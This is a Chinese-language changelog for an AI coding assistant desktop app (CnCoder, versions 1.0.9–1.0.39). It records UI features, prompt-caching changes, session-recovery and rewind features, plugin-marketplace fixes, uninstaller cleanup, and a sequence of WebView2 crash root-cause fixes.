### 新增：仪表盘缓存命中统计（prompt cache 可视化）

> 在「Token 使用统计」面板新增缓存命中展示，直观呈现输入缓存命中率与节省情况，呼应 v1.0.39 的缓存优化目标。

### 变更内容

1. **缓存命中数据透传**：`AgentStreamEvent::InferenceComplete` 新增 `cache_read_tokens` 与 `cache_creation_tokens` 字段（默认缺省，兼容旧会话历史），随会话事件持久化。
2. **仪表盘聚合展示**：`get_dashboard_stats` 从会话历史聚合缓存命中/写入 Token 数，`TokenUsageStats` 新增 `cache_read_tokens` / `cache_creation_tokens` 字段；前端仪表盘在输入/输出分配下方新增「缓存命中」卡片，展示命中 Token 数与占总 Token 比例进度条。

#### 修改文件

- `crates/cncoder-core/src/agent.rs`：`InferenceComplete` 事件新增缓存字段并在两处发送点透传
- `gui/src-tauri/src/lib.rs`：`TokenUsageStats` 新增缓存字段并聚合统计
- `gui/src/types/index.ts`：`TokenUsageStats` 类型补充缓存字段
- `gui/src/components/Dashboard.tsx`：新增「缓存命中」展示卡片

## [1.0.39] - 2026-08-10

### 新增：Token 用量与费用优化 + 状态栏 Ctx 悬停用量显示

> 本次重点优化 Token 使用量与费用：① 底部 Ctx 悬停显示具体用量（已用/总容量，k 为单位）；② 移除底部重复的模型显示（聊天框底部已显示）；③ 提升输入缓存命中率（系统提示词拆分静态/动态，Anthropic 静态前缀标记 cache_control）；④ 强化输出简洁指令，减少输出 Token 与自我重复。

### 变更内容

1. **Ctx 悬停用量显示**：底部状态栏 Ctx 百分比悬停时显示具体 Token 用量，格式为 `已用 / 总容量`（以 k 为单位，如 `4.2k / 200.0k`），来自后端 `context_window` 配置。
2. **移除重复模型显示**：底部状态栏不再显示当前模型名（聊天框底部已显示），避免信息重复。
3. **输入缓存命中率提升**：将系统提示词拆分为「静态前缀 + 动态后缀」两条系统消息。静态前缀（核心规则/沙箱/开发者/项目指令，会话期间几乎不变）在前，动态后缀（目录/技能/记忆/checkpoint/mission/日期）紧随其后。Anthropic 提供商对静态前缀块单独标记 `cache_control: ephemeral`，动态块不标记，避免动态内容变化导致整个静态前缀缓存失效；DeepSeek 等自动前缀缓存提供商同样受益于稳定前缀。
4. **输出 Token 精简**：强化系统提示词「Token 节约原则」，新增「绝不自我重复」与「控制输出规模」两条指令，提示模型避免重复输出、精简面向用户的最终回复。

#### 修改文件

- `gui/src/components/StatusBar.tsx`：Ctx 悬停显示用量、移除模型显示
- `gui/src/components/Layout.tsx`：传递 `contextWindow` 配置
- `crates/cncoder-core/src/context.rs`：强化 Token 节约原则
- `crates/cncoder-core/src/agent.rs`：拆分静态/动态系统提示词
- `crates/cncoder-models/src/provider.rs`：Anthropic 静态前缀标记 cache_control

## [1.0.38] - 2026-08-10

### 修复：启动会话恢复 + 文件树显示 build 目录

> 本次修复两个体验问题：① 启动时不再自动新建空白 D1 对话，而是恢复上次关闭的会话并保持与上次一致；② 文件资源管理器不再隐藏 `build` 目录，与系统资源管理器显示一致。

### 变更内容

1. **启动会话恢复**：修复启动时总是新增一个空白 D1 对话、上一次关闭的会话变成 D2 的问题。现在当本地只有一个空的初始会话时，会用恢复到的会话替换它，保证启动状态与上次关闭一致；仅当历史中没有对话时才保留空白新对话。
2. **文件树显示 build 目录**：从 `list_files`/`list_directory`（GUI 文件树）、`@file` 引用补全、文件/内容搜索（`search_files`/`grep_content`）以及 server 端文件树（`IGNORED_DIRS`）的忽略列表中移除 `"build"`，使 `app` 目录下的 `build` 与 `src` 都能正常显示，点击刷新即可生效。

## [1.0.37] - 2026-08-10

### 新增与修复：按轮次回退 + 对话标签标识 + 插件市场可用性

> 本次围绕三个诉求：① 用户消息左侧增加"回退到本轮聊天之前的状态"按钮（对标 Claude Code `/rewind`）；② 用 D1/D2 文字区分不同对话标签；③ 修复插件管理"暂无插件"误判、市场浏览"一直转圈"，并增强国内访问插件的镜像能力。

### 变更内容

1. **按轮次回退**：新增轮次检查点机制。用户消息进入 Agent 处理前创建带 `round_index` 的检查点并登记；用户消息左侧新增回退按钮，悬停提示"点此回退到本轮聊天之前的状态"。点击后通过 `rewind_to_round` 命令回滚该轮之后的所有文件修改（恢复/删除）并将对话历史截断到该轮之前，随后前端自动重载会话。
2. **对话标签 D1/D2 标识**：会话标签以 D1/D2 文字区分不同对话，当前对话加粗高亮，悬停通过原生 `title` 显示完整对话名（不再使用绿点）。
3. **插件市场"暂无插件"文案**：区分"确实未安装"与"搜索无结果"，未安装时给出"这是正常现象"的引导文案，避免误判。
4. **市场浏览防转圈**：
   - 市场清单拉取改为**并行**（`join_all`）并对整体操作加 **30 秒全局超时**，不再因多个源 × 多个 fallback URL 顺序尝试而长时间"转圈"。
   - 单请求超时由 30s 缩短至 **8s**，快速失败并给出明确提示。
   - 新增**清单缓存**：网络拉取失败时回退展示上次成功缓存，避免"无结果"空等。
5. **国内/镜像访问增强**：GitHub 市场源新增 `ghproxy.net`、`ghfast.top` 等国内可用 CDN/代理镜像，配合原有 jsdelivr/gh-proxy 形成多级 fallback。
6. **兼容 Claude Code 现行市场格式**：支持 `marketplace.json` 的 `plugins:` 顶层格式（新格式），与旧 `skills:` 格式统一归一化，使 `anthropics/claude-plugins-official`、`anthropics/skills` 等官方市场能正确解析出插件列表（此前会因字段不匹配返回空结果）。

#### 修改文件

- `crates/cncoder-core/src/agent.rs`：用户消息入队后创建轮次检查点
- `crates/cncoder-core/src/checkpoint.rs`：`CheckpointMeta.round_index`、`create_round_checkpoint`、`RoundCheckpointInfo` 注册表及查询/清空
- `gui/src-tauri/src/lib.rs`：新增 `rewind_to_round` 命令；`marketplace_search` 并行 + 全局超时 + 缓存回退；会话切换/新建时清空轮次检查点
- `crates/cncoder-plugins/src/marketplace.rs`：8s 超时、多镜像 fallback、`MarketplaceManifest` 支持 `plugins`/`skills` 双格式、清单缓存
- `crates/cncoder-plugins/Cargo.toml`：新增 `futures` 依赖
- `gui/src/components/ChatPanel.tsx`：用户消息回退按钮、D1/D2 会话标签
- `gui/src/components/PluginManager.tsx`：空状态文案、市场加载/防转圈提示
- `gui/src/i18n/locales/zh-CN.ts`、`en.ts`：回退按钮 tooltip 文案

## [1.0.36] - 2026-08-10

### 新增：会话实时保存 + 输出格式化全面提升

> 针对两个核心问题：① 会话历史仅在消息发送/推理结束时保存，长任务运行途中断电或进程被杀会丢失进度；② 对话输出格式化与主流 Coder 项目差距较大，缺少任务步骤序号、任务完成总结与文件修改管理。

### 变更内容

1. **会话实时增量保存**：Agent 运行期间每 2 秒将当前消息与事件流快照保存到会话存储（`persist_session_snapshot`），用户中断（`stop_inference`）时也主动保存一次，避免意外断电/进程被杀导致历史丢失。周期保存失败仅告警不阻断推理。
2. **带序号的多步骤渲染**：重写 Markdown 渲染的 `ol`/`ul`/`li` 组件。有序列表显示为带编号徽标的步骤（CSS 计数器自动编号，支持嵌套逐级重新编号）；无序列表显示为圆点项目符。任务计划/执行步骤可读性大幅提升。
3. **任务完成总结卡片**：Agent 发送 `done` 事件时在对话中自动插入「任务完成总结」卡片，展示本次会话修改/新增/删除的文件列表（含变更类型标签），支持：
   - 展开单个文件查看 diff（复用 DiffViewer 高亮渲染）。
   - 一键「全部接受」修改（清空变更跟踪，磁盘内容保留）。
   - 一键「全部还原」修改（恢复基线检查点状态）。
   - 单独「还原」某个文件的修改。
4. **会话文件变更跟踪**：文件写操作前创建基线检查点时同步记录受影响文件（`record_session_change`），供总结卡片与逐文件 diff/还原使用；`get_session_changes`/`diff_session_file`/`revert_session_file`/`revert_all_session_changes`/`accept_all_session_changes` 后端命令完成数据支撑。
5. **i18n 插值支持**：`t()` 翻译函数新增可选参数，支持 `{key}` 占位符替换（如统计数字），同步补充中英文案。

#### 修改文件

- `gui/src-tauri/src/lib.rs`：新增 `persist_session_snapshot` 周期保存；`stop_inference` 保存；新增会话文件变更相关命令并注册
- `crates/cncoder-core/src/agent.rs`：文件写操作前检查点创建时记录受影响文件到会话变更跟踪
- `crates/cncoder-core/src/checkpoint.rs`：`diff_checkpoint_file_with_current`/`revert_checkpoint_file`/`SessionFileChange`/`record_session_change` 等
- `gui/src/components/ChatPanel.tsx`：`TaskSummaryCard` 组件、`task_summary` 渲染、Markdown 多步骤/圆点渲染
- `gui/src/utils/chatTransformers.ts`：`task_summary` 显示项类型与 `done` 事件生成
- `gui/src/components/DiffViewer.tsx`：导出 `DiffPatchView` 复用
- `gui/src/i18n/index.tsx`：`t()` 支持插值参数
- `gui/src/i18n/locales/zh-CN.ts`、`en.ts`：新增 `chat.summary.*` 文案

## [1.0.35] - 2026-08-10

### 修复：右侧圆点导航高亮逻辑

> 圆点导航此前始终高亮第一个圆点，未跟随点击/滚动，也未体现"最新一轮"。

### 变更内容

1. **高亮跟随点击**：点击某个圆点跳转到对应轮次后，该圆点即高亮。
2. **无点击时默认高亮最新一轮**：新增 `activeDot` 状态，默认取最后一个用户消息（最新一轮）对应的圆点；当新增消息或加载新会话时自动重置到最新一轮。
3. **随滚动实时更新**：通过 Virtuoso `rangeChanged` 监听视口顶部位置，高亮当前视口最近的用户消息轮次；滚动到底部即最新一轮，与"无点击默认高亮最新一轮"一致。

#### 修改文件

- `gui/src/components/ChatPanel.tsx`：新增 `activeDot` 状态与重置效果；Virtuoso 增加 `rangeChanged` 滚动跟踪；圆点高亮条件由 `i === 0` 改为 `i === activeDot`，点击同时设置高亮

## [1.0.34] - 2026-08-10

### 修复：右侧圆点导航不可见 + 会话标签栏文字未隐藏 + 聊天框模型列表不全

> 针对 v1.0.33 引入的三处界面/功能问题集中修复。

### 变更内容

1. **右侧纵向圆点导航不可见**：原圆点采用半透明小尺寸（`bg-text-tertiary/40`、1.5px），在三种主题下几乎不可见。现改为 8px、全不透明度并带描边的圆点（首个高亮为 accent 色，其余 surface 底 + text-secondary 描边），悬停放大并高亮，保证在浅色/深色主题下都清晰可见。
2. **第一行会话标签栏文字未去掉**：此前每个会话标签仍显示会话名文字，加上关闭 `X`、新建 `+`、回放共 4 类内容。现标签文字默认不显示（`hidden`），仅当鼠标悬停在标签上时通过原生 `title` 提示显示会话名；标签本身以紧凑指示点（当前会话高亮）表示，实现"悬停才显示会话名"。
3. **聊天框只能选到单个 deepseek 模型**：`set_config("default_model")` 会把选中模型压入提供商 `available_models`，内置提供商（deepseek 等）初始为空列表时被误写成单元素，随后 `build_provider_config` 误当作自定义模型列表覆盖掉完整内置列表，导致聊天框只剩 `deepseek-v4-pro`。修复：
   - 新增 `is_builtin_provider` 判断，内置提供商即使 `available_models` 被写成单元素也始终使用其内置完整模型列表。
   - `default_model` 处理器仅在 `available_models` 非空时才追加模型，避免污染内置提供商列表。
   - `build_provider_config` 新增 `provider_name` 参数，仅对自定义提供商（非内置）且非空模型列表时才覆盖默认模型列表。

#### 修改文件

- `gui/src/components/ChatPanel.tsx`：圆点导航样式增强；会话标签文字默认隐藏、悬停显示
- `gui/src-tauri/src/lib.rs`：新增 `is_builtin_provider`；修正 `build_provider_config` 参数与内置提供商模型覆盖逻辑；修正 `set_config("default_model")` 对内置提供商模型的污染

## [1.0.33] - 2026-08-10

### 新增：聊天头部两行布局 + 对话历史下拉 + 右侧轮次导航

> 聊天框顶部原先将「会话标签栏 + 当前对话名 + 新建 + 回放」挤在一行，内容过多显示不下；同时长对话缺少快速定位工具。

#### 变更内容

1. **头部改为两行**：
   - 第一行仍是会话标签栏（会话标签 + 关闭 + 新建 `+` + 回放）。
   - 第二行显示当前对话名，右侧新增历史下拉箭头按钮。
2. **对话历史下拉**：点击第二行右侧的历史/箭头按钮，弹出下拉列表展示全部会话历史（标题、消息数、相对时间），点击某一项即可 `get_session` + 加载该会话到当前聊天窗口（复用 `applyLoadedSession` 回调，含 `resume_session` 后端恢复）。
3. **右侧纵向圆点导航**：消息列表右侧生成纵向小圆点，每一个圆点对应一轮用户消息；鼠标悬停显示该轮用户输入的前 15 字预览，点击可精准滚动跳转到对应聊天位置（Virtuoso `scrollToIndex`，居中对齐）。
4. **i18n**：新增 `chat.history`、`chat.history.empty`、`chat.history.messages`、`chat.history.load_failed`、`chat.loading`、`chat.nav.dots` 中英文翻译键。

#### 修改文件

- `gui/src/components/ChatPanel.tsx`：头部拆两行；新增历史下拉（`loadHistory` / `handleLoadFromHistory` / 外部点击关闭）；新增 `userMessagePositions` 与右侧圆点导航；抽出 `applyLoadedSession` 为可复用回调
- `gui/src/i18n/locales/zh-CN.ts`、`gui/src/i18n/locales/en.ts`：新增翻译键

## [1.0.32] - 2026-08-10

### 修复：模型思考超过上下文限制时静默停下，无任何提示

> 当对话上下文接近/超过模型上下文限制时，模型请求会直接失败，此前界面可能静默停下、疑似卡死，用户无法感知发生了什么。

#### 问题根因

- 上下文超限错误（provider 返回 `maximum context length exceeded`、`context length exceeded`、`上下文长度超限` 等）虽能触发自动压缩，但压缩过程本身没有对用户可见的提示，给人的感觉是"直接停止"。
- 部分国内模型的超限错误文案（如 `上下文长度超过`、`超出上下文`、`超出上限`、`内容过长`）未被 `is_context_limit_error` 识别，导致走普通错误分支而非自动压缩重试。

#### 解决方案

1. **进入压缩状态时给出明确可见提示**：状态机进入 `Compacting` 时发送 `Warning` 事件，提示"上下文接近/超过限制，正在自动压缩上下文并继续执行，请稍候..."，前端原样展示。
2. **补充国内模型超限文案识别**：扩展 `is_context_limit_error` 的错误标记，覆盖 `上下文长度超过`、`超出上下文`、`超出上限`、`内容过长`、`输入过长` 等中文文案。
3. **压缩完成事件携带可见内容**：`CompactionPerformed` 序列化时补充 `content` 字段（"上下文已自动压缩（x 条消息 → y 条消息），继续执行中..."），避免前端因空内容将压缩事件过滤掉。
4. **压缩后自动回到构建提示词继续执行**：`step_compact` 完成后通过 `CompactionComplete` 状态转换回到 `BuildingPrompt`，自动重试推理，无需用户干预。

#### 修改文件

- `crates/cncoder-core/src/agent.rs`：`Compacting` 状态发送可见提示；扩展 `is_context_limit_error` 中文文案；压缩完成事件优化
- `gui/src-tauri/src/lib.rs`：`CompactionPerformed` 事件序列化补充 `content` 字段

### 修复：模型把同一段总结重复输出时，后台仅注入恢复提示，重复内容仍污染对话历史

> 执行任务时，部分模型（尤其国内模型）会在单次生成内把同一段"完成摘要/表格"连续重复输出两种格式版本，触发了 Text Loop Recovery 恢复提示，但重复内容仍被写入对话历史并展示给用户，浪费 token 且观感混乱。

#### 问题根因

- 现有 `detect_ngram_repetition` 能正确检测到重复，但处理方式是"注入恢复提示 + 重新推理"，没有清理已经产生的重复内容，脏内容仍进入对话历史。

#### 解决方案

- 新增 `dedup_repeated_block` 去重逻辑，并将其接入 `step_decide` 的 N-gram 检测分支：检测到重复时**优先自动去重**（使用归一化行相似度判断"后半 ≈ 前半"，仅容忍表格/加粗/空白等格式差异），直接保留第一段作为最终回复继续，避免重复内容污染对话历史，也省去一次无谓重跑；仅当无法可靠去重时才回退到原有"注入恢复提示"机制。

#### 修改文件

- `crates/cncoder-core/src/agent.rs`：新增 `dedup_repeated_block` 并接入 `step_decide` N-gram 检测分支；新增单元测试

## [1.0.31] - 2026-08-10

### 修复：卸载时“不保留本地用户数据”未能彻底清除安装残留

> Tauri 默认 NSIS 卸载器在用户勾选“不保留本地用户数据”时，只会删除基于应用标识符（`com.cncoder.app`）的目录，而 CnCoder 真正的用户数据存放在自定义目录中，导致卸载后仍残留大量文件。

#### 问题根因

应用数据实际分布在以下位置，Tauri 卸载器默认只会清理前两个：

| 目录 | 用途 | 默认是否清理 |
| --- | --- | --- |
| `%APPDATA%\com.cncoder.app` | Tauri 应用数据 | ✅ 默认清理 |
| `%LOCALAPPDATA%\com.cncoder.app` | Tauri 应用缓存 | ✅ 默认清理 |
| `%USERPROFILE%\.cncoder` | 主数据（会话/插件/技能/配置/记忆等） | ❌ 残留 |
| `%APPDATA%\cncoder` | 日志 | ❌ 残留 |
| `%LOCALAPPDATA%\cncoder` | ONNX 嵌入模型缓存 | ❌ 残留 |

#### 解决方案

利用 Tauri NSIS 的 `installerHooks` 机制，注入自定义 `NSIS_HOOK_POSTUNINSTALL` 宏：在用户勾选“不保留本地用户数据”且非更新模式时，追加删除上述三个自定义目录及产品名兼容目录。

#### 修改文件
- `gui/src-tauri/nsis/installer_hooks.nsh`（新增）：自定义 NSIS 卸载 Hook，删除 `~/.cncoder`、`%APPDATA%\cncoder`、`%LOCALAPPDATA%\cncoder` 等目录
- `gui/src-tauri/tauri.conf.json`：NSIS 配置新增 `installerHooks: "nsis/installer_hooks.nsh"`

## [1.0.30] - 2026-08-10

### 修复：移除闪退排查遗留的诊断探针，消除稳定性与兼容性隐患

> 前序版本（v1.0.12~v1.0.24）为定位 WebView2 闪退问题，在 `run()` 启动流程中附加了大量运行期诊断代码。v1.0.25 已通过 WebView2 v4 精简方案根治闪退根因，这些诊断探针不再必要，且其中部分存在明确 bug 或稳定性风险，现予以清理。

#### 清理内容

1. **移除 VEH 异常处理器诊断块**：该块硬编码了 `C:\Users\CHY\...\abort_native.log` 用户特定路径（其他机器上无效），并在异常回调内做文件 I/O（在异常上下文中执行 `CreateFileW/WriteFile` 有稳定性风险），纯诊断用
2. **移除 CRT 无效参数处理程序**：拦截后 `abort()` 不再触发，改变了系统默认崩溃行为，可能掩盖真实错误
3. **移除 SIGABRT 信号捕获与 `_set_abort_behavior`**：抑制 abort 行为的纯诊断代码
4. **移除 `windows` crate 依赖**：其 features（`Win32_System_Diagnostics_Debug` 等）均为此类崩溃诊断添加，现已无任何使用点

#### 保留项（正常功能，不影响）
- `SetErrorMode(SEM_NOGPFAULTERRORBOX)`：防止错误弹窗，合理
- WebView2 v4 精简配置（真正的根因修复）
- 日志系统 / panic hook / crash.log 写入：正常日志功能
- `build.rs` 的 `catch_unwind` 重试逻辑：构建期竞态防护，非运行期诊断

#### 修改文件
- `gui/src-tauri/src/lib.rs`：删除 VEH 诊断、CRT 无效参数、SIGABRT 三个诊断块
- `gui/src-tauri/Cargo.toml`：移除未使用的 `windows` 崩溃诊断依赖

## [1.0.29] - 2026-08-10

### 新增：HTML/Markdown 预览、Python 运行与打开目录自动授予沙箱权限

> 三个增强：① 在编辑器打开 `.html` / `.md` 文件时新增「预览」切换按钮（Markdown 实时渲染为富文本、HTML 在沙箱 iframe 中渲染），避免每次都要在外部浏览器查看；② `.py` 文件新增「运行」按钮，调用系统 Python 解释器执行当前文件并把标准输出/错误显示在下方输出面板；③ 打开项目目录后，立即将该项目根目录加入沙箱 `allowed_paths` 并加载其持久化审批规则（类似 VS Code 信任当前文件夹），使项目内文件操作自动放行，减少重复审批。

#### 修改文件
- `gui/src/components/Editor.tsx`：新增 `isPreviewable` 判断、`FilePreview` 组件（ReactMarkdown 渲染 / URL 安全的 iframe）、Python 运行按钮与输出面板
- `gui/src-tauri/src/lib.rs`：新增 `build_sandbox_config`、`run_python_file` 命令（含路径校验、进程隔离、超时/编码处理）；`set_config("project_root")` 与配置热重载时重建 `sandbox_guard` 并授予项目目录默认沙箱权限

## [1.0.27] - 2026-08-10

### 新增：聊天框选中的模型持久化为默认大模型

> 此前在聊天框底部下拉选择模型只更新内存状态，重启后回退到 `config.default_model`。现改为：在聊天框选中模型后，立即通过 `set_config("default_model", model)` 持久化为当前默认大模型，下次打开应用仍保持该模型为默认；后续对话优先调用该模型。

#### 修改文件
- `gui/src/components/ChatPanel.tsx`：模型下拉选择时调用 `invoke("set_config", { key: "default_model", value: model })` 持久化默认模型

## [1.0.26] - 2026-08-10

### 修复：模型配置保存失败——串行化并发 `set_config`

> 在设置页添加大模型时，「连接测试成功」但随后提示「保存失败」。根因是前端通过 `Promise.allSettled` **并发**发出 8 个 `set_config` 命令，后端每个命令都会写入同一个临时文件 `config.toml.tmp` 再 `rename` 为 `config.toml`。Windows 下并发写同一临时文件，前面的保存把 `tmp` 改名走后，后面的 `rename` 找不到源文件而失败，导致配置文件完全未更新（实测 `config.toml` 始终停留在旧配置，`api_keys` 未写入，后续调用报 HTTP 401）。

#### 修复内容

1. `AppState` 新增 `config_save_mutex: Arc<tokio::sync::Mutex<()>>` 配置保存互斥锁
2. `set_config` 中把「读-改-写-保存」整体包在 `config_save_mutex` 内串行执行，保证并发命令不会同时写同一临时文件，保存按序完成、最终配置完整落盘

#### 修改文件
- `gui/src-tauri/src/lib.rs`：`AppState` 增加 `config_save_mutex`；`set_config` 用互斥锁串行化保存流程

## [1.0.25] - 2026-08-09

### 修复：根治 WebView2 闪退——精简激进浏览器参数（WebView2 v4 方案）

> v1.0.24 移除了 VEH 干扰，但安装包仍使用 v3 激进参数，实测在约 46 秒仍会闪退。v1.0.25 验证了根因：v3 方案中 `--disable-features=VizDisplayCompositor` 会在较新 WebView2 中破坏显示合成（该特性已是 Chromium 核心，不可禁用），配合 `--num-raster-threads=1`、`--renderer-process-limit=1`、禁用 Crashpad/RendererCodeIntegrity 等激进参数，进一步削弱渲染与崩溃处理，导致渲染进程约 46 秒卡死 → COM RPC 超时（0x8001010D）→ abort()（0xE0000008）闪退。

#### 修复内容（WebView2 v4 精简方案）

1. 移除 `--disable-features=VizDisplayCompositor`（Chromium 核心特性，禁用会崩塌）
2. 移除 `--disable-features=Crashpad / RendererCodeIntegrity`（崩溃处理必须保留）
3. 移除 `--num-raster-threads=1 / --renderer-process-limit=1`（过度限制渲染能力）
4. 移除 `--disable-backgrounding-occluded-windows / --disable-renderer-backgrounding / --disable-background-networking`（不必要的限制）
5. 移除 `--no-experiments / --disable-field-trial-config`（不影响稳定性）
6. 保留 `--disable-gpu`、`--disable-accelerated-2d-canvas`、`--disable-accelerated-video-decode`（防 GPU 驱动崩溃）
7. 保留 `--disable-sync`、`--disable-extensions`、`--disable-component-update`（降低后台风险）
8. `_set_abort_behavior` 仅抑制 abort 消息输出，**保留 `_CALL_REPORTFAULT`（WER）**，使 abort 仍能生成 LocalDumps 崩溃转储，便于日后定位

#### 验证

- 安装版（v3 配置）：窗口正常创建，约 48-50 秒进程崩溃退出（PROC-EXITED）
- v4 构建：窗口正常，连续运行 100+ 秒稳定不崩溃，无 dump

#### 修改文件
- `gui/src-tauri/src/lib.rs`：WebView2 稳定化配置更新为 v4 精简方案；`_set_abort_behavior` 保留 WER dump 能力

## [1.0.24] - 2026-08-09

### 修复：彻底解决 WebView2 闪退——移除 VEH 异常处理程序（根因修复）

> 从 v1.0.10 到 v1.0.23 反复验证，crash.log 始终显示固定模式：0x8001010D (RPC_E_SERVERCALL_RETRYLATER) → 0xE0000008 (EXCEPTION_ABORT)。v1.0.24 通过深度根因分析，发现闪退的真正原因是 VEH（向量化异常处理程序）干扰了 COM 的正常异常处理机制。

#### 根因分析

`AddVectoredExceptionHandler(1, handler)` 注册了最高优先级的异常处理程序，在 COM 的 SEH（结构化异常处理）之前被调用。当 WebView2 子进程忙碌时，COM 正常返回 `RPC_E_SERVERCALL_RETRYLATER` (0x8001010D) 并通过 SEH 异常进行内部重试。但 VEH 处理程序拦截了这个异常，并执行了以下操作：

1. `CreateFileW` × 2（打开 crash.log 和 weekly log）
2. `SetFilePointer` × 2（定位到文件末尾）
3. `WriteFile` × 2（写入崩溃信息）
4. **`FlushFileBuffers` × 2**（同步磁盘 I/O，可能耗时数毫秒）
5. `CloseHandle` × 2

这 10 次 Windows API 调用（特别是 `FlushFileBuffers` 的同步磁盘 I/O）延迟了 COM 的异常处理，导致 COM 重试超时。WebView2 认为调用失败，触发 `CHECK()` 断言 → `abort()` (0xE0000008) → 进程闪退。

此外，VEH 处理程序还写入 tracing subscriber 的日志文件，可能造成文件 I/O 竞争。VEH 处理程序也缺少重入保护，如果文件 I/O 触发异常，会导致递归调用和栈溢出。

#### 修复内容

1. **移除 VEH 处理程序**：删除 `install_windows_veh()` 函数和 `AddVectoredExceptionHandler` 调用，不再拦截 COM 的正常异常
2. **移除 UEF 处理程序**：删除 `SetUnhandledExceptionFilter` 调用和 `unhandled_exception_filter` 函数
3. **移除 veh_write_crash_log**：删除整个 VEH 安全的文件写入函数及相关数据结构（`CrashLogPaths`、`CRASH_LOG_PATHS`、`VEH_PATH_BUF_SIZE`）
4. **简化 SIGABRT 处理程序**：仅记录到 stderr，不执行文件 I/O
5. **简化 panic hook**：仅使用 `eprintln!` 和 `tracing::error!`，移除直接文件 I/O 和 `thread::sleep`
6. **保留安全设置**：保留 `SetErrorMode`（防止错误对话框）、`_set_invalid_parameter_handler`（防止 CRT abort）、`_set_abort_behavior`（抑制 abort 消息）、WebView2 稳定化参数

#### 修改文件
- `gui/src-tauri/src/lib.rs`：移除 VEH/UEF 相关代码（约 400 行），简化 panic hook 和 SIGABRT 处理程序

## [1.0.23] - 2026-08-09

### 修复：WebView2 闪退根因分析（v3 — 移除冲突参数 + 移除重启机制）

> 从 v1.0.10 到 v1.0.22 反复验证，crash.log 显示固定模式：WebView2 COM RPC 超时（0x8001010D / 0x000006BA）→ CRT 调用 abort()（0xE0000008）。v1.0.22 的 `--in-process-gpu` 与 `--disable-gpu` 互相矛盾，是导致闪退的根本原因。

#### 修复-1: 移除 WebView2 冲突参数（根因修复）
- **根因**：`--in-process-gpu`（GPU 运行在浏览器进程内）与 `--disable-gpu`（禁用 GPU 加速）互相矛盾。Chromium 无法处理这种矛盾状态，导致浏览器进程挂起 → COM RPC 调用超时(0x8001010D) → CRT 调用 abort()(0xE0000008)。
- **修复**：移除 `--in-process-gpu`（与 `--disable-gpu` 冲突）、移除 `--no-sandbox`（保留进程隔离）、移除 `--disable-software-rasterizer`（允许软件渲染回退）。精简 `--disable-features` 列表，移除不可能导致崩溃的 WebRTC/WebXr 等。保留 `--disable-gpu`（防止 GPU 驱动崩溃）、`--renderer-process-limit=1`（限制渲染进程数量）。
- **文件**：`gui/src-tauri/src/lib.rs`。

#### 修复-2: 移除所有重启机制（用户要求）
- **根因**：重启机制掩盖了闪退的根源问题，导致每次版本迭代都在处理症状而非病因。
- **修复**：移除 VEH 处理程序中的 `try_restart_process()` 调用和注册表崩溃计数器。移除 `check_registry_crash_counter()` 函数。SIGABRT 信号处理程序仅记录日志，不重启进程。VEH 和 UEF 保留崩溃日志记录功能用于诊断。
- **文件**：`gui/src-tauri/src/lib.rs`。

## [1.0.22] - 2026-08-09

### 修复：WebView2 子进程崩溃导致的闪退（v2 增强防护）

> 从 v1.0.19 到 v1.0.21 的 crash.log 分析确认了闪退的根本模式：WebView2 子进程（渲染器/GPU/网络）崩溃 → COM RPC 通道断裂（0x8001010D / 0x000006BA）→ 主进程调用 abort()（0xE0000008）。已有重启兜底机制有效但未解决子进程崩溃的根源。

#### 修复-1: WebView2 崩溃防护 v2 增强
- **根因**：WebView2 子进程（特别是 GPU 进程和沙箱 broker 进程）崩溃导致 RPC 通道断裂，主进程无法恢复而调用 abort()。
- **修复**：新增 `--no-sandbox`（禁用沙箱 broker 进程，消除杀毒软件冲突源）、`--disable-site-isolation-trials`（减少子进程数量）、`--disable-background-timer-throttling`（防止后台定时器问题）、`--disable-ipc-flooding-protection`（防止 IPC 通道误杀）、`--in-process-gpu`（GPU 运行在浏览器进程内，消除 GPU 子进程）。新增 `--disable-features=NetworkService,NetworkServiceInProcess,MojoServiceManager` 减少进程间通信复杂度。
- **文件**：`gui/src-tauri/src/lib.rs`。

#### 修复-2: 崩溃计数器参数优化
- **根因**：60s/3次的计数器窗口过于激进，导致重启后立即再次崩溃时计数器快速耗尽。
- **修复**：窗口从 60s 扩展到 300s，阈值从 3 次提高到 5 次。重启延迟从 2000ms 提高到 5000ms，确保前一个 WebView2 子进程完全退出后再启动新进程。
- **文件**：`gui/src-tauri/src/lib.rs`。

## [1.0.9] - 2026-08-04

### 修复：6 轮全面 Bug 审查成果

> 对全项目进行 6 轮串行 bug 审查（核心库/工具执行器/Tauri 命令边界、plugins/sandbox/models/cli、前端组件、codegraph/session 存储、server/并发竞态），共发现并修复 5 个真 bug，其余模块排查后确认为非 bug。

#### FIX-1.1: `glob_match` 在 pattern=`*` 时 panic [Critical]
- **现象**：用户配置 `ignore_patterns` 含 `*`（合理 glob 通配符）时，`background_indexer.rs` 的 `glob_match` 触发 panic。
- **根因**：`if pattern.starts_with('*') && pattern.ends_with('*')` 分支中 `&pattern[1..pattern.len() - 1]`，当 pattern 为单字符 `*` 时 `pattern.len() - 1 = 0`，`&pattern[1..0]` 起始大于结束导致 panic。
- **修复**：显式处理 `pattern == "*"` 返回 true；为 `starts_with('*') && ends_with('*')` 分支增加 `pattern.len() >= 2` 守卫。补充边界测试用例。
- **文件**：`crates/cncoder-codegraph/src/background_indexer.rs`。

#### FIX-1.2: `detect_python_interpreter` / `detect_node_interpreter` Windows 闪窗 [Medium]
- **现象**：Windows 上首次调用 `run_python`/`run_javascript` 工具时，探测解释器过程会闪现控制台窗口。
- **根因**：v1.0.8 修复了 `code_validation.rs` 14 处子进程的 `CREATE_NO_WINDOW`，但遗漏了 `executor.rs` 中 `detect_python_interpreter` 与 `detect_node_interpreter` 的 `std::process::Command::new(cmd).arg("--version").status()` 调用。
- **修复**：为两处 `std::process::Command` 增加 `#[cfg(target_os = "windows")] command.creation_flags(0x08000000)`。
- **文件**：`crates/cncoder-tools/src/executor.rs`。

#### FIX-1.3: `overnight.rs` 字节切片导致中文 panic [High]
- **现象**：夜间任务结果含中文/emoji 且长度 > 200 字节时，生成摘要触发 `byte index is not a char boundary` panic，导致夜间报告崩溃。
- **根因**：注释写"只取前 200 字符作为摘要"，但实际用 `&result[..200]` 字节切片，第 200 字节可能落在多字节 UTF-8 字符中间。
- **修复**：改用 `result.chars().take(200).collect()` 按字符切片，符合注释意图。
- **文件**：`crates/cncoder-core/src/overnight.rs`。

#### FIX-2.1: `os_sandbox.rs` Windows 路径未设 CREATE_NO_WINDOW [Medium]
- **现象**：Windows + 启用 OS 沙箱执行任意命令时闪现控制台窗口。
